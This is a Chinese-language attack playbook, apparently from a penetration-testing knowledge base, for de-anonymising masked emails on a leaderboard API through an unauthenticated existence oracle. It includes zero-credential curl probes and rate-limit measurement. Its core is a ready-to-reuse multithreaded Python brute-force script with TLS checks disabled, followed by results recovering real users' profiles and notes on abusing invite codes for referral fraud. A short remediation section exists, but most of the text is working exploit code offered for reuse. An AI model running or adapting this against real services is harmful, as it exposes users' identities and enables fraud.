# 排行榜掩码邮箱 + 无限速存在性 oracle = 批量去匿名化

## 0. 适用面与前置条件

目标同时具备两条腿：

1. **脱敏数据面**：排行榜 / 活动榜 / 邀请榜等运营接口匿名可读，每条记录同时带稳定主键与高保留度掩码标识。典型掩码规则：`前 3 位明文 + 4 个星号 + 尾段明文`（如 `314****78@qq.com`），即除星号段外全部可读。
2. **三态点查 oracle**：按该标识点查的接口，对「格式非法 / 格式合法但不存在 / 存在」给出字节级可区分响应（本例 400/25B、404/26B、200/417B）。

前置：零账号、零 Cookie、零 Authorization；python3 + http.client 长连接（或任意多线程 HTTP 客户端）；能直连目标（不要走本地代理/中间盒，否则响应被改写，这是最常见的假阴性来源）。

可行性判据（两条同时成立才值得投入）：

- 掩码**无随机盐**：同一 user_id 在 rankings 与 activities 两处掩码逐字一致 ⇒ 掩码是确定性函数，可离线枚举。
- oracle **无速率限制**：50 线程长连接稳定 85~88 req/s、10000 次零 429。注意同主机其它端点（/api/admin/login 约 6 发即 CF 1015）有边缘限速，说明限速按端点/规则配置 —— **必须逐端点量测，不能由同站其它端点推断**。

## 1. 取掩码数据面（零凭据）

```bash
H=https://rankapi.<主域>
curl -sk --noproxy '*' "$H/api/rankings/1d" | head -c 600
curl -sk --noproxy '*' "$H/api/activities" | head -c 600
curl -sk --noproxy '*' "$H/api/invite-rankings/all" | head -c 600
```

实测（task#185）：

- `/api/rankings/1d` → 200/60348B，`token_ranking` + `cost_ranking` 各 100 条，字段含 `rank/user_id/email(掩码)/total_tokens/total_cost`。
- `/api/activities` → 200/137469B，13 期活动共 1250 条记录、436 个 unique 掩码邮箱；且 `directory` 字段泄露绝对部署路径（`/www/wwwroot/<app>/data/activities`）。
- 掩码恒为「前 3 + 4 星号 + 尾段」，无随机盐（同一 user_id 跨接口逐字一致）。

## 2. 确认 oracle 三态（判定核心）

```bash
# ① 格式非法 → 400
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/api/user-report?email=1909"
# ② 格式合法但不存在 → 404
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/api/user-report?email=zz_notexist_0000@qq.com"
# ③ 命中 → 200 完整档案（用已知存在的邮箱做阳性对照）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/api/user-report?email=support@<主域>"
```

| 回执 | 含义 |
|---|---|
| 400 / ~25B `{"error":"invalid email"}` | 格式不合法（可反推校验规则） |
| 404 / ~26B `{"error":"user not found"}` | 格式合法但账号不存在 |
| 200 / ~417B 完整 JSON | 命中：明文 email、user_id、registered_at、user_level、invite_code、request_count、total_tokens、total_cost |

## 3. 量测限速（决定能不能批量）

```bash
# 先 25 线程打 50 发看是否 429/连接重置；再 50 线程跑满 10000 组合，记录耗时与状态分布
```

实测：25 线程 50 发 1.27s（39 req/s）全 404；50 线程 10000 次 27~87s（85~88 req/s），零 429、零封禁、零 CF 拦截。

## 4. 枚举去匿名化脚本（实跑版本，原样保留）

```python
import http.client, ssl, threading, queue, time, json, itertools, collections
HOST = "rankapi.<主域>"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
stats = collections.Counter(); lock = threading.Lock()

def worker(prefix, suffix, dom, q, hits, flag):
    conn = None
    while not flag.is_set():
        try: c = q.get_nowait()
        except queue.Empty: break
        email = f"{prefix}{c}{suffix}@{dom}"
        ok = False
        for attempt in (0, 1):
            try:
                if conn is None:
                    conn = http.client.HTTPSConnection(HOST, timeout=20, context=ctx)
                conn.request("GET", "/api/user-report?email=" + email,
                             headers={"User-Agent": "Mozilla/5.0", "Connection": "keep-alive"})
                r = conn.getresponse(); b = r.read()
                with lock: stats[r.status] += 1
                if r.status == 200:
                    with lock:
                        hits.append((email, b.decode('utf-8', 'replace')))
                    flag.set()
                ok = True; break
            except Exception:
                try: conn and conn.close()
                except: pass
                conn = None
        if not ok:
            with lock: stats["ERR"] += 1
    try: conn and conn.close()
    except: pass

def demask(prefix, suffix, dom, workers=50, charset="0123456789"):
    t0 = time.time(); q = queue.Queue()
    combos = ["".join(c) for c in itertools.product(charset, repeat=4)]
    for c in combos: q.put(c)
    hits = []; flag = threading.Event()
    ts = [threading.Thread(target=worker, args=(prefix, suffix, dom, q, hits, flag), daemon=True) for _ in range(workers)]
    for t in ts: t.start()
    while any(t.is_alive() for t in ts):
        if flag.is_set(): break
        time.sleep(3)
        el = time.time() - t0; tot = sum(v for k, v in stats.items() if k != "ERR")
        print(f"    {prefix}****{suffix}@{dom} {tot}/{len(combos)} {tot/max(el, .1):.0f}/s {el:.0f}s {dict(stats)}", flush=True)
        if tot + stats["ERR"] >= len(combos): break
    flag.set()
    for t in ts: t.join(timeout=2)
    el = time.time() - t0
    print(f"  DONE {prefix}****{suffix}@{dom} {el:.0f}s {dict(stats)} hits={[h[0] for h in hits]}", flush=True)
    return hits, el

if __name__ == "__main__":
    targets = [("314", "78", "qq.com"), ("177", "3679", "163.com"), ("873", "28", "qq.com"),
               ("343", "382", "qq.com"), ("109", "619", "qq.com"), ("751", "9", "qq.com")]
    out = []
    for pre, suf, dom in targets:
        stats.clear()
        hits, el = demask(pre, suf, dom)
        for e, p in hits:
            out.append({"masked": f"{pre}****{suf}@{dom}", "real": e, "profile": json.loads(p), "seconds": round(el, 1)})
            print("PROFILE", p, flush=True)
        with open("demask_results.json", "w") as f:
            f.write(json.dumps(out, ensure_ascii=False, indent=1))
        time.sleep(5)
```

复用时只改 `HOST` 与 `targets`（prefix, suffix, domain）；charset 按掩码段实际字符集调整（纯数字 10^4；字母数字需同时改 `repeat` 与 `charset`，并相应调整组合生成）。

## 5. 实测结果（3/3 命中）

| 掩码 | 命中 user_id | 耗时 | 请求数 |
|---|---|---|---|
| `314****78@qq.com` | 4425 | 51.5s | 4388 |
| `177****3679@163.com` | 1638 | 27.1s | 2284 |
| `873****28@qq.com` | 4460 | 87.4s | 7647 |

三次均 200/417B，返回字段：明文 email、user_id、registered_at、user_level{name,index,days}、invite_code、request_count、total_tokens、total_cost。命中的 user_id 与排行榜记录完全一致，排除「撞库巧合」与假阳性。

`invite_code` 为明文常量，实测可直接拼成 `https://<主站>/register?aff=<code>` 被前端接受（301→200 SPA 正常加载），即可冒用绑定邀请关系、截取返佣。**invite_code 值不入库（<REDACTED>）**。

成本估算：qq.com 占 827/1250，多为手机号/短号型 localpart，搜索空间就是 10^4；436 个 unique 掩码按 85 req/s 理论 ≤1.5 小时可全量去匿名化。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 遍历全 404，连已知存在的邮箱也 404 | 打错端点/租户；先用前端 JS 或活动页里已知真实邮箱做阳性对照 |
| 出现 429 / CF 1015 / 连接重置 | 该端点确有限速；降并发（<5）或改点查键；不要因同站其它端点受限就放弃本端点，反之亦然 |
| 同一 user_id 多次请求掩码不一致 | 掩码带随机盐，本条不适用；改找导出/搜索/详情等其它泄露面 |
| 掩码不是「前3+4星+尾段」 | 先统计样本反推规则（星号数、保留位数、字符集），再定枚举空间 |
| 响应体异常 / 返回 HTML 外壳 | 走了代理或打到 SPA 回退；`--noproxy '*'` 直连，并用不存在路径的体积做基线 |
| 只有 200 但字段为空 | 命中的是被清空的账号；换下一个掩码目标，不必改脚本 |

## 7. 影响与修复

- 影响：把「脱敏排行榜」升级为「全站可去匿名化的明文账号目录 + 明文 invite_code 字典」，并附带精确消费画像（total_cost/total_tokens/request_count/等级/注册时间）。
- 修复：点查接口加鉴权、至少限制为只能查本人（根因）；按 IP + 全局严格限速并接入边缘 Rate Limiting；掩码改为不可枚举形式（全掩码或哈希化标识）；invite_code 与公开榜单数据解耦（用一次性/短时效展示 token）；移除 `directory` 等实现细节字段。

## 8. 与相邻条目的关系

`/api/user-report` 本身零鉴权（finding 1613，kb#27284）是链的上游入口；本条是其下游批量化利用：证明掩码数据面可被还原为明文。两条合看才是完整链路。